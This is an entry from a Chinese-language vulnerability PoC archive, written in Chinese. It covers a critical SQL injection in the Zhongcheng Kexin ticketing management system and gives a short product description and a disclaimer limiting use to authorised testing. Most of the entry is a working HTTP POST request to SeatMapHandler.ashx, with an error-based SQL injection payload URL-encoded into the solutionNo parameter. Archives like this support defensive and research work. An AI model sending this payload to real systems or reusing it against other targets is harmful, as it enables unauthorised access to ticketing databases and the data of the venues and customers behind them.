---
title: 中成科信票务管理系统 SeatMapHandler.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,HW-2024
vendor: ''
product: 中成科信票务管理系统
published: '2024-08-15'
poc: Public
language: http
source: https://gobysec.net/updates#zckxid
biupoc_url: https://poc.biu.life/ti/M66SURJf02LcsbCy49mJd5fcuKuIt_HdWwOsGooysT54r7z_J9Gg2SsEncPw9TEWzbGuNA-gxP8twNLTY2zVo_J1NoxKxDYN0r0RQDuV3HW_PhjDjcDigVoMb4HByA
references: []
---

# 中成科信票务管理系统 SeatMapHandler.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M66SURJf02LcsbCy49mJd5fcuKuIt_HdWwOsGooysT54r7z_J9Gg2SsEncPw9TEWzbGuNA-gxP8twNLTY2zVo_J1NoxKxDYN0r0RQDuV3HW_PhjDjcDigVoMb4HByA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,HW-2024
- **影响产品**：中成科信票务管理系统
- **收录日期**：2024-08-15
- **PoC 状态**：Public

## 描述

中成科信票务业务综合管理平台对大数据处理能力，高并发量响应时间、严苛环境稳定性等指标有较高要求。业务综合管理平台具有全方位的票务实时监管和统计功能，对于提高旅游景区的现代化管理水平有着显著的经济效益和社会效率。

## PoC

```http
POST /SystemManager/Comm/SeatMapHandler.ashx HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 318
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36

Method=GetZoneInfo&solutionNo=%27+AND+7821+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28107%29%2BCHAR%28122%29%2BCHAR%28118%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%287821%3D7821%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28113%29%2BCHAR%28112%29%2BCHAR%28107%29%2BCHAR%28113%29%29%29--+Vjyh
```

独立文件：[`pocs/2024/2024_中成科信票务管理系统-seatmaphandler-ashx-sql-注入漏洞.http`](../../pocs/2024/2024_中成科信票务管理系统-seatmaphandler-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#zckxid
- 无
